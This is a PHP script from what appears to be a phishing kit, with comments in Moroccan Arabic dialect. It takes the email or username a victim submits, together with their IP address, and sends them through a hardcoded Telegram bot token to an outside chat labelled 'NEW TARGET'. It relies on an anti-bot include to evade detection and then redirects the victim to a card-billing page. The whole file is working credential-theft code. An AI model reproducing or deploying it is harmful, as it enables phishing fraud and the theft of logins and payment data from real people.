<?php
include 'antibot.php'; // ديما خلي هادي هي الأولى

$botToken = "8711900606:AAFby_H8dKTi90REDtQzgGmhGZRrN8eOZ2Q";
$ids = ["-1003924755960"]; // الـ ID ديالك وديال صاحبك

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $email = $_POST['email'];
    $ip = $_SERVER['REMOTE_ADDR'];

    // تنسيق الميساج بالـ Markdown (بحال اللي عندك فالتصويرة)
    $msg = "🚀 **NEW TARGET ENTERED [NARKO]** 🚀\n\n";
    $msg .= "👤 **Email/User:** `$email` \n";
    $msg .= "🌐 **IP:** $ip \n";
    $msg .= "➡️ *Status: Proceeding to Billing...*";

    // حلقة باش يصيفط ليكم بجوج
    foreach ($ids as $chatId) {
        $url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=" . urlencode($msg) . "&parse_mode=Markdown";
        @file_get_contents($url);
    }

    // تحويل الضحية لصفحة الكارطة
    header("Location: billing.php");
    exit();
}
?>
